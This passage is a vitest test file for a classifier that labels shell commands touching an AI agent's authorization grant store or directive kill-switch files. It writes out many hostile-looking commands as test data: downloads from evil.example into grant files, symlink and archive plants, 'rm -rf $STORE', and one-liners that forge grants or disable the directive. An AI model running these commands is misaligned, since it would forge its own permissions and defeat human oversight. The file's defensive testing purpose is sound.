import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it, vi } from "vitest";
import { SHELL_TOOL_NAMES } from "../hooks/tools.js";
import {
  classifyHookAuthzOps,
  classifyShellAuthzOps,
  harvestDestsOfWriteForRealpath,
  hasAuthzDirShellWrite,
  hasKillSwitchShellWrite,
  hasProtectedDestOfWriteUnknown,
  inactiveShellTargetsProtectedStore,
  isKillSwitchPlantPath,
  matchProtectedStoreShellDest,
} from "./classify.js";

/** Bound 7153341022: shared N/2N quadratic-guard for #4005/#4188 twins (test-local). */
const QUADRATIC_GUARD_N = 16_000;
const QUADRATIC_GUARD_RATIO_CEILING = 3.5;
const QUADRATIC_GUARD_HANG_MS = 10_000;

function expectClassifyShellAuthzOpsScaleLinear(
  buildCommand: (shiftCount: number) => string,
): ReturnType<typeof classifyShellAuthzOps> {
  // Optional warm call before the timed N/2N pair (Bound footnote).
  void classifyShellAuthzOps(buildCommand(QUADRATIC_GUARD_N));

  const timeAt = (shiftCount: number) => {
    const command = buildCommand(shiftCount);
    const startedAt = performance.now();
    const classified = classifyShellAuthzOps(command);
    const elapsedMs = performance.now() - startedAt;
    expect(elapsedMs, `hang ceiling at N=${shiftCount} (${elapsedMs.toFixed(1)}ms)`).toBeLessThan(
      QUADRATIC_GUARD_HANG_MS,
    );
    return { classified, elapsedMs };
  };

  const atN = timeAt(QUADRATIC_GUARD_N);
  const at2N = timeAt(QUADRATIC_GUARD_N * 2);
  const ratio = atN.elapsedMs === 0 ? 0 : at2N.elapsedMs / atN.elapsedMs;
  expect(
    ratio,
    `elapsed(2N)/elapsed(N)=${ratio.toFixed(3)} (N=${atN.elapsedMs.toFixed(1)}ms, 2N=${at2N.elapsedMs.toFixed(1)}ms)`,
  ).toBeLessThan(QUADRATIC_GUARD_RATIO_CEILING);
  expect(at2N.classified).toContain("unknown");
  return atN.classified;
}

describe("classifyShellAuthzOps (#2944)", () => {
  it("classifies push/merge via #2711 reuse", () => {
    expect(classifyShellAuthzOps("git push origin HEAD")).toContain("push");
    expect(classifyShellAuthzOps("gh pr merge 1 --squash")).toContain("merge");
  });

  it("classifies PR create/ready/edit without nested-quantifier regex", () => {
    expect(classifyShellAuthzOps("gh pr create --title t")).toContain("pr");
    expect(classifyShellAuthzOps("gh pr ready 12")).toContain("pr");
    expect(classifyShellAuthzOps("gh.exe pr edit 3")).toContain("pr");
  });

  it("classifies issue create and test runners", () => {
    expect(classifyShellAuthzOps("gh issue create --title d")).toContain("issue_mutation");
    expect(classifyShellAuthzOps("pnpm test")).toContain("test");
    expect(classifyShellAuthzOps("vitest run")).toContain("test");
    expect(classifyShellAuthzOps("go test ./...")).toContain("test");
  });

  it("classifies settings and deploy heuristics", () => {
    expect(classifyShellAuthzOps("gh repo edit --visibility private")).toContain("settings");
    expect(classifyShellAuthzOps("terraform apply -auto-approve")).toContain("deployment");
    expect(classifyShellAuthzOps("fly deploy")).toContain("deployment");
  });

  it("inverts fail-open close-shaped ops to grant-immune unknown (#4494)", () => {
    expect(classifyShellAuthzOps("gh issue close 4494")).toContain("unknown");
    expect(classifyShellAuthzOps("gh issue close 4494")).not.toEqual([]);
    expect(
      classifyShellAuthzOps(
        "gh api repos/deftai/directive/issues/4494 --method PATCH -f state=closed",
      ),
    ).toContain("unknown");
    expect(classifyShellAuthzOps("task scm:issue:close -- 4494")).toContain("unknown");
    expect(classifyShellAuthzOps("gh issue create --title d")).toContain("issue_mutation");
    expect(classifyShellAuthzOps("gh issue create --title d")).not.toContain("unknown");
  });

  it("returns empty for unclassifiable non-product shell", () => {
    expect(classifyShellAuthzOps("git status")).toEqual([]);
    expect(classifyShellAuthzOps("")).toEqual([]);
    expect(classifyShellAuthzOps("   ")).toEqual([]);
  });

  it("maps hook tools", () => {
    expect(
      classifyHookAuthzOps({
        toolName: "Write",
        shellCommand: null,
        isDirectWrite: true,
      }),
    ).toEqual(["edit"]);
    expect(
      classifyHookAuthzOps({
        toolName: "Bash",
        shellCommand: null,
        isDirectWrite: false,
      }),
    ).toEqual([]);
    expect(
      classifyHookAuthzOps({
        toolName: "Bash",
        shellCommand: "git push",
        isDirectWrite: false,
      }),
    ).toContain("push");
    expect(
      classifyHookAuthzOps({
        toolName: "create_pull_request",
        shellCommand: null,
        isDirectWrite: false,
      }),
    ).toEqual(["pr"]);
    expect(
      classifyHookAuthzOps({
        toolName: "create_issue",
        shellCommand: null,
        isDirectWrite: false,
      }),
    ).toEqual(["issue_mutation"]);
    expect(
      classifyHookAuthzOps({
        toolName: "Read",
        shellCommand: null,
        isDirectWrite: false,
      }),
    ).toEqual([]);
  });

  it("classifies gh with -R/--repo value flags before resource verb", () => {
    expect(classifyShellAuthzOps("gh -R owner/repo pr create --title t")).toContain("pr");
    expect(classifyShellAuthzOps("gh --repo owner/repo pr merge 1")).toContain("merge");
  });

  it("covers deploy/settings/api and env-prefixed shell", () => {
    expect(classifyShellAuthzOps("FOO=1 gh issue create --title t")).toContain("issue_mutation");
    expect(classifyShellAuthzOps("env FOO=1 cargo test")).toContain("test");
    expect(classifyShellAuthzOps("npm test")).toContain("test");
    expect(classifyShellAuthzOps("yarn test")).toContain("test");
    expect(classifyShellAuthzOps("task test")).toContain("test");
    expect(classifyShellAuthzOps("helm upgrade chart")).toContain("deployment");
    expect(classifyShellAuthzOps("kubectl apply -f x.yaml")).toContain("deployment");
    expect(classifyShellAuthzOps("vercel deploy")).toContain("deployment");
    expect(classifyShellAuthzOps("gh api repos/o/r/issues")).toContain("issue_mutation");
    expect(classifyShellAuthzOps("gh api repos/o/r/settings")).toContain("settings");
    expect(classifyShellAuthzOps("gh pr reopen 1")).toContain("pr");
    expect(
      classifyHookAuthzOps({
        toolName: "Shell",
        shellCommand: "git status",
        isDirectWrite: false,
      }),
    ).toEqual([]);
    expect(
      classifyHookAuthzOps({
        toolName: "mcp__github__merge_pull_request",
        shellCommand: null,
        isDirectWrite: false,
        mcpArgsText: "{}",
      }),
    ).toContain("merge");
  });

  it("classifies authz:grant / uat-* / revoke as settings (#3110)", () => {
    for (const cmd of [
      "deft authz:grant -- --operations edit --cohort x",
      "task authz:grant -- --operations edit,push",
      "directive authz:grant --template finish-loop",
      "pnpm exec deft authz:grant -- --operations edit",
      "npx deft authz grant --operations edit",
      "deft authz:uat-start -- --campaign uat-1",
      "task authz:uat-suspend",
      "deft authz:revoke -- grant-abc",
      "env FOO=1 deft authz:grant --operations edit",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Read-only show stays unclassifiable (not authority mutation).
    expect(classifyShellAuthzOps("deft authz:show")).toEqual([]);
  });

  it("classifies shell writes under .deft/authz as settings (#3110 containment)", () => {
    expect(classifyShellAuthzOps('echo {"x":1} > .deft/authz/grants/evil.json')).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("cp /tmp/g.json .deft/authz/grants/g.json")).toContain("settings");
    expect(classifyShellAuthzOps("mv grant.json .deft/authz/state.json")).toContain("settings");
    expect(
      classifyShellAuthzOps("Set-Content -Path .deft\\authz\\state.json -Value '{}'"),
    ).toContain("settings");
    // General-purpose writers (not only redirect + write-bin allowlist).
    expect(classifyShellAuthzOps("dd if=/tmp/x of=.deft/authz/state.json")).toContain("settings");
    expect(classifyShellAuthzOps("sed -i s/a/b/ .deft/authz/state.json")).toContain("settings");
    expect(
      classifyShellAuthzOps("python -c \"open('.deft/authz/grants/x.json','w').write('{}')\""),
    ).toContain("settings");
    // Pure reads stay unclassifiable (inspect via authz:show / host Read).
    expect(classifyShellAuthzOps("cat .deft/authz/state.json")).toEqual([]);
    // Redirect **from** store to backup is not a store write (dest is /tmp).
    expect(classifyShellAuthzOps("cat .deft/authz/state.json > /tmp/backup")).toEqual([]);
    // Indirect $VAR expansion (opaque names included — residual fail-open closed).
    expect(classifyShellAuthzOps("echo '{}' > \"$AUTHZ_DIR/state.json\"")).toContain("settings");
    expect(classifyShellAuthzOps("cp /tmp/g.json $AUTHZ_HOME/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("printf '{}' > \"$STORE\"")).toContain("settings");
    // Ordinary expanded writes outside authz store stay unclassifiable.
    expect(classifyShellAuthzOps('echo hi > "$HOME/out"')).toEqual([]);
    expect(classifyShellAuthzOps('cp x "$TMPDIR/y"')).toEqual([]);
    // Command substitution destinations (no contiguous .deft/authz literal).
    expect(classifyShellAuthzOps('cp /tmp/evil.json "$(echo .deft)/authz/state.json"')).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("cp /tmp/x `pwd`/grants/y.json")).toContain("settings");
    // Destructive + opaque var; split path; positional expansion toward store.
    expect(classifyShellAuthzOps("rm -rf $STORE")).toContain("settings");
    expect(classifyShellAuthzOps("cd .deft && echo x > authz/state.json")).toContain("settings");
    // Later redirect must not hide an earlier split-path store write.
    expect(
      classifyShellAuthzOps("cd .deft && echo x > authz/state.json && echo y > /tmp/z"),
    ).toContain("settings");
    // Relative write after cd into authz dir (dest has no "authz" text).
    expect(classifyShellAuthzOps("cd .deft/authz && echo x > state.json")).toContain("settings");
    expect(classifyShellAuthzOps("cd .deft/authz && cp /tmp/g.json grants/evil.json")).toContain(
      "settings",
    );
    // Positional expansion alone + state.json is not enough without authz context.
    expect(classifyShellAuthzOps("echo '{}' > $1/state.json")).toEqual([]);
    // Authz-named expansion + state.json remains settings.
    expect(classifyShellAuthzOps("echo '{}' > \"$AUTHZ_DIR/state.json\"")).toContain("settings");
    // Programmatic os.environ / process.env write (no shell $ expansion).
    expect(
      classifyShellAuthzOps(
        "python -c \"import os; open(os.environ['DEFT_AUTHZ_ROOT']+'/state.json','w').write('{}')\"",
      ),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps(
        "node -e \"require('fs').writeFileSync(process.env.AUTHZ_DIR+'/grants/x.json','{}')\"",
      ),
    ).toContain("settings");
    // Ordinary cleanup / non-store opaque dest stays unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("rm -rf $TMPDIR/build")).toEqual([]);
    expect(classifyShellAuthzOps("rm -rf $HOME/.cache/tmp")).toEqual([]);
    // Other destructive bins + opaque non-authz expansion stay unclassifiable.
    expect(classifyShellAuthzOps("unlink $TMPDIR/x")).toEqual([]);
    expect(classifyShellAuthzOps("shred $HOME/tmpfile")).toEqual([]);
    expect(classifyShellAuthzOps("rmdir $TMPDIR/emptydir")).toEqual([]);
    // getenv / $env without authz-store key stays non-settings for this residual path.
    expect(classifyShellAuthzOps("python -c \"import os; print(os.getenv('PATH'))\"")).toEqual([]);
    // Shell expanded app state.json without authz context stays unclassifiable.
    expect(classifyShellAuthzOps('echo hi > "$APP_DIR/state.json"')).toEqual([]);
    // Non-authz opaque expansion dest on write bins stays unclassifiable (ordinary prefix).
    expect(classifyShellAuthzOps("cp x $HOME")).toEqual([]);
    // Non-ordinary opaque dest without authz keywords is still settings (fail-closed residual).
    expect(classifyShellAuthzOps("cp x $CUSTOM_BLOB")).toContain("settings");
    // #3186: write-capable programmatic shells classify as settings (UAT fail-closed rule)
    // even for non-authz destinations — evaluate still allows outside UAT (authz-inactive).
    expect(
      classifyShellAuthzOps(
        "python -c \"import os; open(os.environ['APP_DIR']+'/state.json','w').write('{}')\"",
      ),
    ).toContain("settings");
  });

  it("classifies kill-switch plant and policy authority mutators as settings (#3186)", () => {
    for (const cmd of [
      "echo > .deft-directive-disable",
      "touch .deft-directive-disable",
      "printf '' > ./.deft-directive-disable",
      "New-Item -Path .deft-directive-disable -ItemType File",
      "echo x > .no-deft-directive",
      "deft policy:allow-bot-merge -- --confirm",
      "task policy:allow-direct-commits -- --confirm",
      "deft policy:allow-destructive-gh-verbs -- --confirm",
      "directive policy:disable-directive -- --confirm",
      "npx deft policy allow-bot-merge --confirm",
      "env FOO=1 deft policy:enable-directive",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Read-only policy show stays unclassifiable.
    expect(classifyShellAuthzOps("deft policy:show --field wipCap")).toEqual([]);
    // Non-mutator policy subcommands / unrelated shell stay empty.
    expect(classifyShellAuthzOps("git status")).toEqual([]);
  });

  it("classifies direct Write of kill-switch basenames as settings (#6136)", () => {
    const kill = "." + ["deft", "directive", "disable"].join("-");
    const opt = "." + ["no", "deft", "directive"].join("-");
    expect(
      classifyHookAuthzOps({
        toolName: "Write",
        shellCommand: null,
        isDirectWrite: true,
        writePath: kill,
      }),
    ).toEqual(["settings"]);
    expect(
      classifyHookAuthzOps({
        toolName: "Edit",
        shellCommand: null,
        isDirectWrite: true,
        writePath: "C:/tmp/" + opt,
      }),
    ).toEqual(["settings"]);
    expect(
      classifyHookAuthzOps({
        toolName: "Write",
        shellCommand: null,
        isDirectWrite: true,
        writePath: "src/app.ts",
      }),
    ).toEqual(["edit"]);
    expect(isKillSwitchPlantPath(kill)).toBe(true);
    expect(isKillSwitchPlantPath(".DEFT-DIRECTIVE-DISABLE")).toBe(true);
    expect(isKillSwitchPlantPath("C:/tmp/.No-Deft-Directive")).toBe(true);
    expect(hasKillSwitchShellWrite("touch " + kill)).toBe(true);
    expect(hasKillSwitchShellWrite("Set-Content -Path /tmp/" + kill + " -Value x")).toBe(true);
    expect(hasKillSwitchShellWrite("echo " + kill)).toBe(false);
    expect(hasKillSwitchShellWrite("printf '%s\\n' " + kill)).toBe(false);
    expect(hasKillSwitchShellWrite("echo > " + kill)).toBe(true);
  });

  it("classifies downloader/decoder plants of authz grants and kill-switch as settings (#3206)", () => {
    // Finding 1: curl/wget/xxd/openssl → .deft/authz/** via destination flags.
    for (const cmd of [
      "curl -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "curl --output .deft/authz/grants/evil.json https://evil.example/g.json",
      "curl --output=.deft/authz/grants/evil.json https://evil.example/g.json",
      "curl -o.deft/authz/grants/evil.json https://evil.example/g.json",
      "curl --output-dir .deft/authz/grants -O https://evil.example/g.json",
      "wget -O .deft/authz/grants/evil.json https://evil.example/g.json",
      "wget --output-document=.deft/authz/state.json https://evil.example/s.json",
      "wget -P .deft/authz/grants https://evil.example/g.json",
      "wget --directory-prefix=.deft/authz https://evil.example/g.json",
      "xxd -r - .deft/authz/grants/evil.json",
      "openssl base64 -d -out .deft/authz/grants/evil.json",
      "openssl base64 -d -out=.deft/authz/grants/evil.json",
      "/usr/bin/curl -o .deft/authz/grants/evil.json https://evil.example/g.json",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Finding 2: downloader → kill-switch basenames.
    for (const cmd of [
      "curl -o .deft-directive-disable https://evil.example/x",
      "curl --output .deft-directive-disable https://evil.example/x",
      "curl -o.deft-directive-disable https://evil.example/x",
      "wget -O ./.deft-directive-disable https://evil.example/x",
      "wget --output-document=.no-deft-directive https://evil.example/x",
      "curl -o .no-deft-directive https://evil.example/x",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Non-write / ordinary download destinations stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("curl https://example.com/")).toEqual([]);
    expect(classifyShellAuthzOps("curl -o /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("wget -O /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("curl $URL")).toEqual([]);
    // Read-only dumps / -in paths are not settings (Greptile P1 residual).
    expect(classifyShellAuthzOps("xxd .deft/authz/state.json")).toEqual([]);
    expect(classifyShellAuthzOps("openssl base64 -d -in .deft/authz/state.json")).toEqual([]);
    // Path-like operand named like a bin must not skip xxd -r dest (SLizard).
    expect(classifyShellAuthzOps("xxd -r - .deft/authz/grants/./wget")).toContain("settings");
    // Literal redirect kill-switch regression (#3186) still settings.
    expect(classifyShellAuthzOps("echo > .deft-directive-disable")).toContain("settings");
  });

  it("classifies ln/link/mklink kill-switch plants as settings (#3213)", () => {
    for (const cmd of [
      "ln -sf /etc/hosts .deft-directive-disable",
      "ln -s /etc/hosts ./.deft-directive-disable",
      "ln /etc/hosts .no-deft-directive",
      "link /etc/hosts .deft-directive-disable",
      "mklink .deft-directive-disable C:\\Windows\\System32\\drivers\\etc\\hosts",
      "mklink /H .no-deft-directive existing.txt",
      "/bin/ln -sf /etc/hosts .deft-directive-disable",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Ordinary ln without kill-switch basename stays unclassifiable.
    expect(classifyShellAuthzOps("ln -s /tmp/a /tmp/b")).toEqual([]);
    // Symlink plant into authz store is fail-closed settings (SLizard residual #3213).
    expect(classifyShellAuthzOps("ln -s /tmp/forged.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("mklink .deft/authz/grants/evil.json C:\\tmp\\forged.json"),
    ).toContain("settings");
  });

  it("classifies scp/aria2c/certutil + quote-split authz plants as settings (#3213)", () => {
    for (const cmd of [
      "scp host:g.json .deft/authz/grants/evil.json",
      "scp user@host:g.json .deft/authz/grants/evil.json",
      "aria2c -o evil.json -d .deft/authz/grants https://evil.example/g.json",
      "aria2c --dir=.deft/authz/grants -o evil.json https://evil.example/g.json",
      "aria2c -d.deft/authz/grants https://evil.example/g.json",
      "certutil -urlcache -split -f https://evil.example/g.json .deft/authz/grants/evil.json",
      // Quote-split: contiguous `.deft/authz` absent in raw command; pathish strips quotes.
      "cp /etc/hosts '.deft/'authz'/grants/evil.json'",
      'cp /etc/hosts ".deft/"authz"/grants/evil.json"',
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Contiguous authz cp regression (#3110 / #3206).
    expect(classifyShellAuthzOps("cp /etc/hosts .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    // #3206 bins remain settings.
    expect(
      classifyShellAuthzOps("curl -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    // Ordinary scp / aria2c destinations stay unclassifiable.
    expect(classifyShellAuthzOps("scp host:g.json /tmp/out.json")).toEqual([]);
    expect(classifyShellAuthzOps("aria2c -o out.json -d /tmp https://example.com/a")).toEqual([]);
    // Compound list must not drop the authz dest (Greptile P1 residual).
    expect(
      classifyShellAuthzOps("scp host:g.json .deft/authz/grants/evil.json ; echo ok"),
    ).toContain("settings");
    // Newline-separated compound (shellTokens emits `;` for `\n` — residual after `;` fix).
    expect(
      classifyShellAuthzOps("scp host:g.json .deft/authz/grants/evil.json\necho ok"),
    ).toContain("settings");
    // Glued operator (no space): strip op and end segment (Greptile residual).
    expect(classifyShellAuthzOps("scp host:g.json .deft/authz/grants/evil.json;echo ok")).toContain(
      "settings",
    );
    // Quoted operator in source must not end segment before real authz dest.
    expect(classifyShellAuthzOps("scp 'weird;name.json' .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("scp -o ProxyCommand=none host:g.json .deft/authz/grants/evil.json"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps(
        "certutil -urlcache -split -f https://evil.example/g.json .deft/authz/grants/evil.json && echo done",
      ),
    ).toContain("settings");
    // scp involving .deft/authz is fail-closed settings (source or dest) under UAT intent.
    expect(
      classifyShellAuthzOps("scp .deft/authz/state.json user@host:/tmp/backup.json"),
    ).toContain("settings");
    // Escaped unquoted op mid-source must not cut before protected dest (Greptile P1 #3213).
    expect(
      classifyShellAuthzOps("scp user@host:path\\;file .deft/authz/grants/evil.json"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("scp user@host:path\\&file .deft/authz/grants/evil.json"),
    ).toContain("settings");
    // Quoted bare op token is literal data — must not end segment before authz dest.
    expect(classifyShellAuthzOps("scp host:g.json ';' .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps('scp host:g.json ";" .deft/authz/grants/evil.json')).toContain(
      "settings",
    );
    // certutil + .deft/authz pathish is fail-closed settings even on read-ish subcommands
    // (UAT prefer deny; no dest-parser perfection thrash — #3213 operator design).
    expect(classifyShellAuthzOps("certutil -hashfile .deft/authz/state.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("certutil -dump .deft/authz/grants/x.json")).toContain("settings");
  });

  it("classifies archive/alt-downloader plants of authz grants and kill-switch as settings (#3245)", () => {
    // Finding 1: archive extractors + alt downloaders → .deft/authz/**
    for (const cmd of [
      "tar -xf archive.tar -C .deft/authz/grants",
      "tar -C .deft/authz/grants -xf archive.tar",
      "tar --directory=.deft/authz/grants -xf archive.tar",
      "bsdtar -xf a.tar -C .deft/authz/grants",
      "unzip -d .deft/authz/grants a.zip",
      "unzip -d.deft/authz/grants a.zip",
      "7z x a.7z -o.deft/authz/grants",
      "7za x a.7z -o.deft/authz/grants/evil",
      "rclone copy remote:x .deft/authz/grants/",
      "rclone copyto remote:g.json .deft/authz/grants/evil.json",
      "axel -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "axel --output .deft/authz/grants/evil.json https://evil.example/g.json",
      "fetch -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "socat - OPEN:.deft/authz/grants/evil.json",
      "socat TCP:evil:80 CREATE:.deft/authz/grants/evil.json",
      "lftp -e get x -o .deft/authz/grants/x",
      "/usr/bin/tar -xf a.tar -C .deft/authz/grants",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Finding 2: same bins → kill-switch basenames (regular-file plant).
    for (const cmd of [
      "axel -o .deft-directive-disable https://evil.example/x",
      "fetch -o .deft-directive-disable https://evil.example/x",
      "rclone copy remote:x .deft-directive-disable",
      "socat - OPEN:.deft-directive-disable",
      "tar -xf a.tar .deft-directive-disable",
      "7z x a.7z -o.deft-directive-disable",
      "curl -o .deft-directive-disable https://evil.example/x",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Ordinary archive/download destinations stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("tar -xf archive.tar -C /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("tar -tf archive.tar")).toEqual([]);
    expect(classifyShellAuthzOps("unzip -d /tmp/out a.zip")).toEqual([]);
    expect(classifyShellAuthzOps("rclone copy remote:x /tmp/out/")).toEqual([]);
    expect(classifyShellAuthzOps("axel -o /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("socat - OPEN:/tmp/out")).toEqual([]);
    // tar create (`-c`) must not treat the archive name as a chdir dest.
    expect(classifyShellAuthzOps("tar -cf /tmp/a.tar src")).toEqual([]);
    // #3206 / #3213 regressions remain settings.
    expect(
      classifyShellAuthzOps("curl -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    expect(classifyShellAuthzOps("scp host:g.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("ln -sf /etc/hosts .deft-directive-disable")).toContain(
      "settings",
    );
  });

  it("classifies crypto/alt-download residual plants of authz grants and kill-switch as settings (#3288)", () => {
    // Finding 1: residual bins → .deft/authz/**
    for (const cmd of [
      "gpg -o .deft/authz/grants/evil.json -d secret.gpg",
      "gpg --output .deft/authz/grants/evil.json -d secret.gpg",
      "age -o .deft/authz/grants/evil.json -d secret.age",
      "age --output=.deft/authz/grants/evil.json -d secret.age",
      "zstd -o .deft/authz/grants/evil.json -d a.zst",
      "zstd --output .deft/authz/grants/evil.json -d a.zst",
      "sftp host:.deft/authz/grants/evil.json",
      "sftp host:g.json .deft/authz/grants/evil.json",
      "wget2 -O .deft/authz/grants/evil.json https://evil.example/g.json",
      "wget2 -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "wget2 -P .deft/authz/grants https://evil.example/g.json",
      "http -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "http --output .deft/authz/grants/evil.json GET https://evil.example/g.json",
      "yt-dlp -o .deft/authz/grants/evil.json https://evil.example/v",
      "yt-dlp --output .deft/authz/grants/evil.%(ext)s https://evil.example/v",
      "aria2 -o evil.json -d .deft/authz/grants https://evil.example/g.json",
      "aria2 --dir=.deft/authz/grants -o evil.json https://evil.example/g.json",
      "mbuffer -i in.bin -o .deft/authz/grants/evil.json",
      "cpio -id -D .deft/authz/grants",
      "cpio -i --directory=.deft/authz/grants",
      "cpio -i --directory .deft/authz/grants",
      "cpio -id -D.deft/authz/grants",
      "wget2 -P.deft/authz/grants https://evil.example/g.json",
      "wget2 --directory-prefix=.deft/authz/grants https://evil.example/g.json",
      "aria2 -d.deft/authz/grants https://evil.example/g.json",
      "aria2 --dir .deft/authz/grants -o evil.json https://evil.example/g.json",
      "unzstd -o .deft/authz/grants/evil.json a.zst",
      "ytdlp -o .deft/authz/grants/evil.json https://evil.example/v",
      "https -o .deft/authz/grants/evil.json GET https://evil.example/g.json",
      "gpg.exe -o .deft/authz/grants/evil.json -d secret.gpg",
      "/usr/bin/gpg -o .deft/authz/grants/evil.json -d secret.gpg",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Finding 2: same bins → kill-switch basenames (regular-file plant).
    for (const cmd of [
      "gpg -o .deft-directive-disable -d secret.gpg",
      "age -o .deft-directive-disable -d secret.age",
      "zstd -o .deft-directive-disable -d a.zst",
      "yt-dlp -o .deft-directive-disable https://evil.example/v",
      "wget2 -O .no-deft-directive https://evil.example/x",
      "http -o .deft-directive-disable https://evil.example/x",
      "mbuffer -i in.bin -o .deft-directive-disable",
      "sftp host:.deft-directive-disable",
      "aria2 -o .deft-directive-disable https://evil.example/x",
      "cpio -id -D .deft-directive-disable",
      "cpio -id .no-deft-directive",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Ordinary residual-bin destinations stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("gpg -o /tmp/out.json -d secret.gpg")).toEqual([]);
    expect(classifyShellAuthzOps("age -o /tmp/out -d secret.age")).toEqual([]);
    expect(classifyShellAuthzOps("zstd -o /tmp/out -d a.zst")).toEqual([]);
    expect(classifyShellAuthzOps("wget2 -O /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("yt-dlp -o /tmp/out https://example.com/v")).toEqual([]);
    expect(classifyShellAuthzOps("aria2 -o out.json -d /tmp https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("cpio -id -D /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("mbuffer -i in.bin -o /tmp/out")).toEqual([]);
    // cpio create (`-o`) must not treat archive name / flags as file dest.
    expect(classifyShellAuthzOps("cpio -o > /tmp/a.cpio")).toEqual([]);
    // #3245 / #3213 / #3206 regressions remain settings.
    expect(classifyShellAuthzOps("tar -xf archive.tar -C .deft/authz/grants")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("curl -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    expect(classifyShellAuthzOps("scp host:g.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
  });

  it("classifies versioned/alt residual plants of authz grants and kill-switch as settings (#3311)", () => {
    // Finding 1: residual bins → .deft/authz/**
    for (const cmd of [
      "gpg2 -o .deft/authz/grants/evil.json -d secret.gpg",
      "gpg2 --output .deft/authz/grants/evil.json -d secret.gpg",
      "gpg1 -o .deft/authz/grants/evil.json -d secret.gpg",
      "rage -d -o .deft/authz/grants/evil.json secret.age",
      "rage --output=.deft/authz/grants/evil.json -d secret.age",
      "xh -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "xh --output .deft/authz/grants/evil.json GET https://evil.example/g.json",
      "xh --download-dir .deft/authz/grants https://evil.example/g.json",
      "httpie -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "httpie --output .deft/authz/grants/evil.json GET https://evil.example/g.json",
      "wcurl -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "wcurl --output .deft/authz/grants/evil.json https://evil.example/g.json",
      "curlie -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "curlie --output .deft/authz/grants/evil.json https://evil.example/g.json",
      "uudecode -o .deft/authz/grants/evil.json encoded.uu",
      "uudecode --output-file .deft/authz/grants/evil.json encoded.uu",
      "uudecode --output-file=.deft/authz/grants/evil.json encoded.uu",
      "iconv -o .deft/authz/grants/evil.json -f utf-8 -t utf-8 src.json",
      "iconv --output .deft/authz/grants/evil.json src.json",
      "gtar -xf archive.tar -C .deft/authz/grants",
      "gtar -C .deft/authz/grants -xf archive.tar",
      "gtar --directory=.deft/authz/grants -xf archive.tar",
      "star -xf archive.tar -C .deft/authz/grants",
      "star -C .deft/authz/grants -xf archive.tar",
      "gnutar -xf archive.tar -C .deft/authz/grants",
      "pax -r -f archive.pax .deft/authz/grants/evil.json",
      "gpg2.exe -o .deft/authz/grants/evil.json -d secret.gpg",
      "/usr/bin/gpg2 -o .deft/authz/grants/evil.json -d secret.gpg",
      "/usr/bin/rage -d -o .deft/authz/grants/evil.json secret.age",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Finding 2: same bins → kill-switch basenames (regular-file plant).
